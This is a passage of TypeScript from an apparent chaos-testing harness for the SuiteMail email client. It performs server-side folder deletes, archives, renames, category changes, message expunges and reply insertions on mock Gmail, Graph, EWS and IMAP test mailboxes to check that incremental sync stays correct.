            labelId: target.id,
          });
          return `deletedLabel=${target.id}`;
        });
      } else if (mb.providerKind === "msgraph") {
        await safeAttack("wave9-folder-delete", mb.accountId, "graph-delete-synced-folder", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/mailFolders?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; displayName: string }> };
          const target = (listRes.value ?? []).find((f) => f.displayName === folderName);
          if (!target) return "not-found";
          const delRes = await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/${encodeURIComponent(target.id)}`, {
            method: "DELETE",
            headers: auth,
          });
          if (!delRes.ok) throw new Error(`DELETE mailFolder failed: HTTP ${delRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-deleted-folder", {
            accountId: mb.accountId,
            folderName,
            deletedMessageSubject: messageSubject,
          });
          return `deletedFolder=${target.id}`;
        });
      } else if (mb.providerKind === "ews") {
        await safeAttack("wave9-folder-delete", mb.accountId, "ews-delete-synced-folder", async () => {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });

          const findXml = await (
            await soap(
              `<m:FindFolder Traversal="Deep"><m:FolderShape><t:BaseShape>Default</t:BaseShape></m:FolderShape><m:ParentFolderIds><t:DistinguishedFolderId Id="msgfolderroot"/></m:ParentFolderIds></m:FindFolder>`,
            )
          ).text();

          let folderId: string | null = null;
          const folderRegex = /<t:Folder>[\s\S]*?<\/t:Folder>/g;
          for (const match of findXml.matchAll(folderRegex)) {
            const block = match[0];
            if (!block.includes(`<t:DisplayName>${folderName}</t:DisplayName>`)) continue;
            const idMatch = block.match(/<t:FolderId Id="([^"]+)"/);
            if (idMatch?.[1]) {
              folderId = idMatch[1];
              break;
            }
          }
          if (!folderId) return "not-found";

          const delRes = await soap(
            `<m:DeleteFolder DeleteType="HardDelete"><m:FolderIds><t:FolderId Id="${folderId}"/></m:FolderIds></m:DeleteFolder>`,
          );
          if (!delRes.ok) throw new Error(`EWS DeleteFolder failed: HTTP ${delRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-deleted-folder", {
            accountId: mb.accountId,
            folderName,
            deletedMessageSubject: messageSubject,
          });
          return `deletedFolder=${folderId}`;
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

        await safeAttack("wave9-folder-delete", mb.accountId, "imap-delete-synced-folder", async () => {
          const replies = await runImapScript(host, port, mb.email, mb.secret, [`DELETE "${folderName}"`]);
          const delReply = replies[1] ?? "";
          if (!delReply.includes(" OK ")) {
            throw new Error(`IMAP DELETE failed: ${delReply.trim()}`);
          }
          await adminFault(ep.adminUrl, "/fault/record-deleted-folder", {
            accountId: mb.accountId,
            folderName,
            deletedMessageSubject: messageSubject,
          });
          return `deletedFolder=${folderName}`;
        });
      }
    }),
  );
}

/**
 * Wave 10: Server-side message archive (INBOX -> Archive move) on an ALREADY-SYNCED
 * multi-message conversation ("Invoice #4082 Attached [<accountId>]" in INBOX +
 * "Re: Invoice #4082 Attached [<accountId>]" in Sent) over each server's real wire protocol.
 *
 * Tests whether SuiteMail's incremental/delta sync:
 *  - removes `INBOX` from `thread_labels` for the archived conversation,
 *  - avoids leaving duplicate message rows (old ID + new ID),
 *  - applies the destination `archive` label (folder-based providers),
 *  - keeps the moved message and its Sent sibling in the same thread with accurate `message_count`.
 */
async function runWave10ServerSideMessageMove(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const targetTopic = "Invoice #4082 Attached";

  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const targetSubject = `${targetTopic} [${mb.accountId}]`;
      const siblingSubject = `Re: ${targetSubject}`;

      if (mb.providerKind === "gmail") {
        await safeAttack("wave10-message-move", mb.accountId, "gmail-archive-synced-thread", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?q=${encodeURIComponent(targetTopic)}`, {
              headers: auth,
            })
          ).json()) as { messages?: Array<{ id: string }> };
          const ids = (listRes.messages ?? []).map((m) => m.id);
          for (const id of ids) {
            const modRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${id}/modify`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ removeLabelIds: ["INBOX"] }),
            });
            if (!modRes.ok) throw new Error(`Gmail modify failed: HTTP ${modRes.status}`);
          }
          if (ids.length > 0) {
            await adminFault(ep.adminUrl, "/fault/record-moved-message", {
              accountId: mb.accountId,
              subject: targetSubject,
              siblingSubject,
              forbiddenLabelId: "INBOX",
            });
          }
          return `archived=${ids.length}`;
        });
      } else if (mb.providerKind === "msgraph") {
        await safeAttack("wave10-message-move", mb.accountId, "graph-move-inbox-to-archive", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/inbox/messages?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; subject?: string }> };
          const matching = (listRes.value ?? []).filter((m) => (m.subject ?? "").trim() === targetSubject);
          for (const m of matching) {
            const moveRes = await fetch(`${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(m.id)}/move`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ destinationId: "archive" }),
            });
            if (!moveRes.ok) throw new Error(`Graph move failed: HTTP ${moveRes.status}`);
          }
          if (matching.length > 0) {
            await adminFault(ep.adminUrl, "/fault/record-moved-message", {
              accountId: mb.accountId,
              subject: targetSubject,
              siblingSubject,
              forbiddenLabelId: "INBOX",
              expectedLabelId: "archive",
            });
          }
          return `moved=${matching.length}`;
        });
      } else if (mb.providerKind === "ews") {
        await safeAttack("wave10-message-move", mb.accountId, "ews-move-inbox-to-archive", async () => {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });

          const findXml = await (
            await soap(
              `<m:FindItem Traversal="Shallow"><m:ItemShape><t:BaseShape>Default</t:BaseShape></m:ItemShape><m:ParentFolderIds><t:DistinguishedFolderId Id="inbox"/></m:ParentFolderIds></m:FindItem>`,
            )
          ).text();

          const itemIds: string[] = [];
          const msgRegex = /<t:Message>[\s\S]*?<\/t:Message>/g;
          for (const match of findXml.matchAll(msgRegex)) {
            const block = match[0];
            if (!block.includes(`<t:Subject>${targetSubject}</t:Subject>`)) continue;
            const idMatch = block.match(/<t:ItemId Id="([^"]+)"/);
            if (idMatch?.[1]) itemIds.push(idMatch[1]);
          }

          for (const id of itemIds) {
            const moveRes = await soap(
              `<m:MoveItem><m:ToFolderId><t:DistinguishedFolderId Id="archive"/></m:ToFolderId><m:ItemIds><t:ItemId Id="${id}"/></m:ItemIds></m:MoveItem>`,
            );
            if (!moveRes.ok) throw new Error(`EWS MoveItem failed: HTTP ${moveRes.status}`);
          }
          if (itemIds.length > 0) {
            await adminFault(ep.adminUrl, "/fault/record-moved-message", {
              accountId: mb.accountId,
              subject: targetSubject,
              siblingSubject,
              forbiddenLabelId: "INBOX",
              expectedLabelId: "archive",
            });
          }
          return `moved=${itemIds.length}`;
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

        await safeAttack("wave10-message-move", mb.accountId, "imap-uid-move-inbox-to-archive", async () => {
          const searchRes = await runImapScript(host, port, mb.email, mb.secret, [
            `SELECT "INBOX"`,
            `UID SEARCH SUBJECT "${targetTopic}"`,
          ]);
          const searchReply = searchRes[2] ?? "";
          const match = searchReply.match(/^\* SEARCH\s+([0-9 ]+)$/m);
          const uids = match?.[1]
            ? match[1]
                .trim()
                .split(/\s+/)
                .filter((u) => /^\d+$/.test(u))
            : [];
          if (uids.length > 0) {
            const moveRes = await runImapScript(host, port, mb.email, mb.secret, [
              `SELECT "INBOX"`,
              `UID MOVE ${uids.join(",")} "Archive"`,
            ]);
            const moveReply = moveRes[2] ?? "";
            if (!moveReply.includes(" OK ")) {
              throw new Error(`IMAP UID MOVE failed: ${moveReply.trim()}`);
            }
            await adminFault(ep.adminUrl, "/fault/record-moved-message", {
              accountId: mb.accountId,
              subject: targetSubject,
              siblingSubject,
              forbiddenLabelId: "INBOX",
              expectedLabelId: "archive",
            });
          }
          return `moved=${uids.length}`;
        });
      }
    }),
  );
}

/**
 * Wave 11: Server-side custom folder/label RENAME on an ALREADY-SYNCED multi-message
 * conversation (root message filed in custom folder `RenameOrig_<accountId>`, newer
 * follow-up reply in `INBOX`) over each server's real wire protocol.
 *
 * Tests whether SuiteMail's incremental/delta sync:
 *  - updates `labels` (and `folder_sync_state` on IMAP/Proton) cleanly from old -> new name,
 *  - avoids duplicating or dropping messages in the renamed folder,
 *  - keeps root + reply unified in the same thread with accurate `message_count`,
 *  - preserves the `INBOX` label on the thread (instead of overwriting `thread_labels` with
 *    only the renamed folder's label when the re-synced root message is older than the INBOX reply).
 */
async function runWave11ServerSideFolderRename(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const oldFolderName = `RenameOrig_${mb.accountId}`;
      const newFolderName = `RenameAfter_${mb.accountId}`;
      const rootSubject = `Renamed Folder Root [${mb.accountId}]`;
      const replySubject = `Re: ${rootSubject}`;

      if (mb.providerKind === "gmail") {
        await safeAttack("wave11-folder-rename", mb.accountId, "gmail-rename-synced-label", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/labels`, { headers: auth })
          ).json()) as { labels?: Array<{ id: string; name: string }> };
          const target = (listRes.labels ?? []).find((l) => l.name === oldFolderName);
          if (!target) return "not-found";
          const patchRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/labels/${encodeURIComponent(target.id)}`, {
            method: "PATCH",
            headers: auth,
            body: JSON.stringify({ name: newFolderName }),
          });
          if (!patchRes.ok) throw new Error(`PATCH label failed: HTTP ${patchRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-renamed-folder", {
            accountId: mb.accountId,
            oldFolderName,
            newFolderName,
            rootSubject,
            replySubject,
            requiredLabelId: "INBOX",
          });
          return `renamedLabel=${target.id}->${newFolderName}`;
        });
      } else if (mb.providerKind === "msgraph") {
        await safeAttack("wave11-folder-rename", mb.accountId, "graph-rename-synced-folder", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/mailFolders?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; displayName: string }> };
          const target = (listRes.value ?? []).find((f) => f.displayName === oldFolderName);
          if (!target) return "not-found";
          const patchRes = await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/${encodeURIComponent(target.id)}`, {
            method: "PATCH",
            headers: auth,
            body: JSON.stringify({ displayName: newFolderName }),
          });
          if (!patchRes.ok) throw new Error(`PATCH mailFolder failed: HTTP ${patchRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-renamed-folder", {
            accountId: mb.accountId,
            oldFolderName,
            newFolderName,
            rootSubject,
            replySubject,
            requiredLabelId: "INBOX",
          });
          return `renamedFolder=${target.id}->${newFolderName}`;
        });
      } else if (mb.providerKind === "ews") {
        await safeAttack("wave11-folder-rename", mb.accountId, "ews-rename-synced-folder", async () => {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });

          const findXml = await (
            await soap(
              `<m:FindFolder Traversal="Deep"><m:FolderShape><t:BaseShape>Default</t:BaseShape></m:FolderShape><m:ParentFolderIds><t:DistinguishedFolderId Id="msgfolderroot"/></m:ParentFolderIds></m:FindFolder>`,
            )
          ).text();

          let folderId: string | null = null;
          const folderRegex = /<t:Folder>[\s\S]*?<\/t:Folder>/g;
          for (const match of findXml.matchAll(folderRegex)) {
            const block = match[0];
            if (!block.includes(`<t:DisplayName>${oldFolderName}</t:DisplayName>`)) continue;
            const idMatch = block.match(/<t:FolderId Id="([^"]+)"/);
            if (idMatch?.[1]) {
              folderId = idMatch[1];
              break;
            }
          }
          if (!folderId) return "not-found";

          const updRes = await soap(
            `<m:UpdateFolder><m:FolderChanges><t:FolderChange><t:FolderId Id="${folderId}"/><t:Updates><t:SetFolderField><t:FieldURI FieldURI="folder:DisplayName"/><t:Folder><t:DisplayName>${newFolderName}</t:DisplayName></t:Folder></t:SetFolderField></t:Updates></t:FolderChange></m:FolderChanges></m:UpdateFolder>`,
          );
          if (!updRes.ok) throw new Error(`EWS UpdateFolder failed: HTTP ${updRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-renamed-folder", {
            accountId: mb.accountId,
            oldFolderName,
            newFolderName,
            rootSubject,
            replySubject,
            requiredLabelId: "INBOX",
          });
          return `renamedFolder=${folderId}->${newFolderName}`;
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;

        await safeAttack("wave11-folder-rename", mb.accountId, "imap-rename-synced-folder", async () => {
          const replies = await runImapScript(host, port, mb.email, mb.secret, [
            `RENAME "${oldFolderName}" "${newFolderName}"`,
          ]);
          const renReply = replies[1] ?? "";
          if (!renReply.includes(" OK ")) {
            throw new Error(`IMAP RENAME failed: ${renReply.trim()}`);
          }
          await adminFault(ep.adminUrl, "/fault/record-renamed-folder", {
            accountId: mb.accountId,
            oldFolderName,
            newFolderName,
            rootSubject,
            replySubject,
            requiredLabelId: "INBOX",
          });
          return `renamedFolder=${oldFolderName}->${newFolderName}`;
        });
      }
    }),
  );
}

/**
 * Wave 12 — Exchange/Graph category & Focused-Inbox partial-thread delta + server-side mutation.
 *
 * Targets `storeGraphPage` / `recomputeThread` in `src/services/microsoft/graphSync.ts`
 * (shared by both Microsoft Graph and EWS):
 *  12A) A seeded root message in INBOX has category `BoardReview` (and on EWS, Focused Inbox
 *       `0x1213 = 0`). Deliver a follow-up Sent reply in the SAME `conversationId` with
 *       `categories: []` and no Focused property. Incremental delta sync returns ONLY the
 *       new Sent reply, testing whether `recomputeThread` clobbers the root message's
 *       `category:BoardReview` (Graph + EWS) and `FOCUSED` (EWS) labels.
 *  12B) On a separate single-message thread (`Category Update Target`), mutate `categories`
 *       from `["OldTag"]` -> `["NewTag"]` (and on EWS, toggle `0x1213` from Focused `"0"` ->
 *       Other `"1"`) over each server's real wire protocol.
 */
async function runWave12ExchangeCategoryAndFocusedDelta(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      if (mb.providerKind !== "msgraph" && mb.providerKind !== "ews") return;

      const rootSubject = `Categorized Thread Root [${mb.accountId}]`;
      const replySubject = `Re: ${rootSubject}`;
      const updateSubject = `Category Update Target [${mb.accountId}]`;
      const convId = `CONV_CAT_FOCUSED_${mb.accountId}`;

      // 12A: Deliver Sent reply in same conversation without categories / Focused property
      await safeAttack(
        "wave12-category-focused",
        mb.accountId,
        `${mb.providerKind}-partial-thread-reply-preserves-category-focused`,
        async () => {
          await adminFault(ep.adminUrl, "/fault/deliver-exchange-reply", {
            providerKind: mb.providerKind,
            email: mb.email,
            folder: "sentitems",
            subject: replySubject,
            conversationId: convId,
            inReplyTo: `<cat-root-${mb.accountId}@seed.test>`,
          });
          await adminFault(ep.adminUrl, "/fault/record-category-expectation", {
            accountId: mb.accountId,
            subject: rootSubject,
            replySubject,
            mustHaveLabels:
              mb.providerKind === "ews"
                ? ["INBOX", "SENT", "category:BoardReview", "FOCUSED"]
                : ["INBOX", "SENT", "category:BoardReview"],
            mustNotHaveLabels: [],
          });
          return `deliveredSentReply=${convId}`;
        },
      );

      // 12B: Server-side category replacement + (on EWS) Focused -> Other mutation
      if (mb.providerKind === "msgraph") {
        await safeAttack("wave12-category-focused", mb.accountId, "graph-server-side-category-update", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/messages?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; subject?: string }> };
          const target = (listRes.value ?? []).find((m) => (m.subject ?? "").trim() === updateSubject);
          if (!target) return "not-found";
          const patchRes = await fetch(`${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(target.id)}`, {
            method: "PATCH",
            headers: auth,
            body: JSON.stringify({ categories: ["NewTag"] }),
          });
          if (!patchRes.ok) throw new Error(`Graph PATCH categories failed: HTTP ${patchRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-category-expectation", {
            accountId: mb.accountId,
            subject: updateSubject,
            mustHaveLabels: ["INBOX", "category:NewTag"],
            mustNotHaveLabels: ["category:OldTag"],
          });
          return `updatedCategories=${target.id}:OldTag->NewTag`;
        });
      } else {
        await safeAttack("wave12-category-focused", mb.accountId, "ews-server-side-category-and-focused-update", async () => {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });

          const findXml = await (
            await soap(
              `<m:FindItem Traversal="Shallow"><m:ItemShape><t:BaseShape>Default</t:BaseShape></m:ItemShape><m:ParentFolderIds><t:DistinguishedFolderId Id="inbox"/></m:ParentFolderIds></m:FindItem>`,
            )
          ).text();

          let itemId: string | null = null;
          const msgRegex = /<t:Message>[\s\S]*?<\/t:Message>/g;
          for (const match of findXml.matchAll(msgRegex)) {
            const block = match[0];
            if (!block.includes(`<t:Subject>${updateSubject}</t:Subject>`)) continue;
            const idMatch = block.match(/<t:ItemId Id="([^"]+)"/);
            if (idMatch?.[1]) {
              itemId = idMatch[1];
              break;
            }
          }
          if (!itemId) return "not-found";

          const updRes = await soap(
            `<m:UpdateItem ConflictResolution="AlwaysOverwrite" MessageDisposition="SaveOnly"><m:ItemChanges><t:ItemChange><t:ItemId Id="${itemId}"/><t:Updates>` +
              `<t:SetItemField><t:FieldURI FieldURI="item:Categories"/><t:Message><t:Categories><t:String>NewTag</t:String></t:Categories></t:Message></t:SetItemField>` +
              `<t:SetItemField><t:ExtendedFieldURI PropertyTag="0x1213" PropertyType="Integer"/><t:Message><t:ExtendedProperty><t:ExtendedFieldURI PropertyTag="0x1213" PropertyType="Integer"/><t:Value>1</t:Value></t:ExtendedProperty></t:Message></t:SetItemField>` +
              `</t:Updates></t:ItemChange></m:ItemChanges></m:UpdateItem>`,
          );
          if (!updRes.ok) throw new Error(`EWS UpdateItem failed: HTTP ${updRes.status}`);
          await adminFault(ep.adminUrl, "/fault/record-category-expectation", {
            accountId: mb.accountId,
            subject: updateSubject,
            mustHaveLabels: ["INBOX", "category:NewTag"],
            mustNotHaveLabels: ["category:OldTag", "FOCUSED"],
          });
          return `updatedCategoryAndFocused=${itemId}:OldTag->NewTag,Focused->Other`;
        });
      }
    }),
  );
}

/**
 * Wave 13 — Partial-Thread Single-Message Expunge / Deletion (all 5 providers).
 *
 * Permanently deletes ONLY the newest message (`Re: Partial Expunge Thread [<accountId>]`)
 * from an already-synced 2-message INBOX conversation over each server's real wire protocol,
 * WITHOUT invalidating any sync cursor. The deleted newest message was unread, starred,
 * carried the thread's only attachment, had a 5-hour-newer timestamp, and had a distinct
 * snippet (`EPHEMERAL_DELETED_SECRET_<accountId>`).
 *
 * Tests whether each provider's incremental/delta sync recomputes the surviving thread row's
 * `message_count`, `is_read`, `is_starred`, `snippet`, `last_message_at`, and `has_attachments`
 * from the surviving root message instead of leaving stale deleted-message metadata behind.
 */
async function runWave13PartialThreadExpunge(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const survivingSubject = `Partial Expunge Thread [${mb.accountId}]`;
      const deletedSubject = `Re: Partial Expunge Thread [${mb.accountId}]`;
      const forbiddenSnippetToken = `EPHEMERAL_DELETED_SECRET_${mb.accountId}`;

      const recordExpectation = async () => {
        await adminFault(ep.adminUrl, "/fault/record-partial-expunge", {
          accountId: mb.accountId,
          survivingSubject,
          deletedSubject,
          forbiddenSnippetToken,
          expectedIsRead: true,
          expectedIsStarred: false,
          expectedHasAttachments: false,
        });
      };

      if (mb.providerKind === "gmail") {
        await safeAttack("wave13-partial-expunge", mb.accountId, "gmail-delete-newest-in-thread", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?q=${encodeURIComponent(forbiddenSnippetToken)}`, {
              headers: auth,
            })
          ).json()) as { messages?: Array<{ id: string }> };
          const ids = (listRes.messages ?? []).map((m) => m.id);
          if (ids.length !== 1) {
            throw new Error(`Expected 1 Gmail reply matching ${forbiddenSnippetToken}, got ${ids.length}`);
          }
          const delRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${ids[0]}`, {
            method: "DELETE",
            headers: auth,
          });
          if (!delRes.ok) throw new Error(`Gmail DELETE failed: HTTP ${delRes.status}`);
          await recordExpectation();
          return `deletedReply=${ids[0]}`;
        });
      } else if (mb.providerKind === "msgraph") {
        await safeAttack("wave13-partial-expunge", mb.accountId, "graph-delete-newest-in-thread", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/messages?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ id: string; subject?: string }> };
          const matching = (listRes.value ?? []).filter((m) => (m.subject ?? "").trim() === deletedSubject);
          if (matching.length !== 1) {
            throw new Error(`Expected 1 Graph reply matching "${deletedSubject}", got ${matching.length}`);
          }
          const delRes = await fetch(`${ep.graphUrl}/v1.0/me/messages/${matching[0]!.id}`, {
            method: "DELETE",
            headers: auth,
          });
          if (!delRes.ok) throw new Error(`Graph DELETE failed: HTTP ${delRes.status}`);
          await recordExpectation();
          return `deletedReply=${matching[0]!.id}`;
        });
      } else if (mb.providerKind === "ews") {
        await safeAttack("wave13-partial-expunge", mb.accountId, "ews-delete-newest-in-thread", async () => {
          const soap = async (body: string) =>
            fetch(ep.ewsUrl, {
              method: "POST",
              headers: {
                "Content-Type": "text/xml; charset=utf-8",
                Authorization: `Bearer ${mb.secret}`,
                "X-AnchorMailbox": mb.email,
              },
              body: `<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:m="http://schemas.microsoft.com/exchange/services/2006/messages" xmlns:t="http://schemas.microsoft.com/exchange/services/2006/types"><soap:Body>${body}</soap:Body></soap:Envelope>`,
            });

          const findXml = await (
            await soap(
              `<m:FindItem Traversal="Shallow"><m:ItemShape><t:BaseShape>Default</t:BaseShape></m:ItemShape><m:ParentFolderIds><t:DistinguishedFolderId Id="inbox"/></m:ParentFolderIds></m:FindItem>`,
            )
          ).text();

          const itemIds: string[] = [];
          const msgRegex = /<t:Message>[\s\S]*?<\/t:Message>/g;
          for (const match of findXml.matchAll(msgRegex)) {
            const block = match[0];
            if (!block.includes(`>${deletedSubject}<`)) continue;
            const idMatch = block.match(/<t:ItemId Id="([^"]+)"/);
            if (idMatch?.[1]) itemIds.push(idMatch[1]);
          }
          if (itemIds.length !== 1) {
            throw new Error(`Expected 1 EWS reply matching "${deletedSubject}", got ${itemIds.length}`);
          }
          const delRes = await soap(
            `<m:DeleteItem DeleteType="HardDelete"><m:ItemIds><t:ItemId Id="${itemIds[0]}"/></m:ItemIds></m:DeleteItem>`,
          );
          if (!delRes.ok) throw new Error(`EWS HardDelete failed: HTTP ${delRes.status}`);
          await recordExpectation();
          return `deletedReply=${itemIds[0]}`;
        });
      } else if (mb.providerKind === "imap" || mb.providerKind === "proton") {
        const host = mb.providerKind === "imap" ? ep.imapHost : ep.protonHost;
        const port = mb.providerKind === "imap" ? ep.imapPort : ep.protonPort;
        const folders = mb.providerKind === "proton" ? ["INBOX", "All Mail"] : ["INBOX"];

        await safeAttack("wave13-partial-expunge", mb.accountId, "imap-expunge-newest-in-thread", async () => {
          let totalExpunged = 0;
          for (const folder of folders) {
            const searchRes = await runImapScript(host, port, mb.email, mb.secret, [
              `SELECT "${folder}"`,
              `UID SEARCH SUBJECT "${deletedSubject}"`,
            ]);
            const searchReply = searchRes[2] ?? "";
            const match = searchReply.match(/^\* SEARCH\s+([0-9 ]+)$/m);
            const uids = match?.[1]
              ? match[1]
                  .trim()
                  .split(/\s+/)
                  .filter((u) => /^\d+$/.test(u))
              : [];
            if (uids.length > 0) {
              await runImapScript(host, port, mb.email, mb.secret, [
                `SELECT "${folder}"`,
                `UID STORE ${uids.join(",")} +FLAGS (\\Deleted)`,
                `EXPUNGE`,
              ]);
              totalExpunged += uids.length;
            }
          }
          if (totalExpunged === 0) {
            throw new Error(`Expected IMAP reply matching "${deletedSubject}", got 0`);
          }
          await recordExpectation();
          return `expungedReplyCount=${totalExpunged}`;
        });
      }
    }),
  );
}

/**
 * Wave 14 — Attachment-Free Reply on Attachment-Bearing Thread (all 5 providers).
 *
 * Delivers an unread, plain-text reply with ZERO attachments (`Re: Attachment Preservation Thread [<accountId>]`)
 * into an already-synced 1-message INBOX thread whose root message carries `signed-contract-<accountId>.pdf`,
 * WITHOUT invalidating any sync cursor.
 *
 * Tests whether each provider's incremental/delta sync preserves `threads.has_attachments = 1`
 * when the newly synced delta batch contains only the attachment-free reply (while the earlier
 * attachment-bearing root message is already in SQLite), and verifies `attachments` + `messages_fts`.
 */
async function runWave14AttachmentPreservationOnReply(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;

  await Promise.all(
    manifest.mailboxes.map(async (mb) => {
      const rootSubject = `Attachment Preservation Thread [${mb.accountId}]`;
      const replySubject = `Re: ${rootSubject}`;
      const rootMsgId = `<att-preserve-root-${mb.accountId}@seed.test>`;
      const rootToken = `ATT_PRESERVE_ROOT_${mb.accountId}`;
      const replyToken = `ATT_PRESERVE_REPLY_${mb.accountId}`;
      const expectedAttachmentFilename = `signed-contract-${mb.accountId}.pdf`;

      const recordExpectation = async () => {
        await adminFault(ep.adminUrl, "/fault/record-attachment-preservation", {
          accountId: mb.accountId,
          rootSubject,
          replySubject,
          expectedAttachmentFilename,
          rootToken,
          replyToken,
        });
      };

      if (mb.providerKind === "gmail") {
        await safeAttack("wave14-attachment-preserve", mb.accountId, "gmail-attachment-free-reply", async () => {
          const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
          const listRes = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?q=${encodeURIComponent(rootToken)}`, {
              headers: auth,
            })
          ).json()) as { messages?: Array<{ id: string; threadId: string }> };
          const root = listRes.messages?.[0];
          if (!root?.threadId) {
            throw new Error(`Expected 1 Gmail root matching ${rootToken}, got ${listRes.messages?.length ?? 0}`);
          }
          const raw = buildMimeMessage({
            from: "Marcus Vance <marcus@acme.test>",
            to: [mb.email],
            subject: replySubject,
            date: new Date(),
            messageId: `<att-preserve-reply-${mb.accountId}@chaos.test>`,
            inReplyTo: rootMsgId,
            references: [rootMsgId],
            textBody: `${replyToken} — plain-text follow-up reply with zero attachments.`,
          });
          const insRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages`, {
            method: "POST",
            headers: auth,
            body: JSON.stringify({
              threadId: root.threadId,
              labelIds: ["INBOX", "UNREAD"],
              raw: Buffer.from(raw, "utf8").toString("base64url"),
            }),
          });
          if (!insRes.ok) throw new Error(`Gmail insert reply failed: HTTP ${insRes.status}`);
          await recordExpectation();
          return `threadId=${root.threadId}`;
        });
      } else if (mb.providerKind === "msgraph" || mb.providerKind === "ews") {
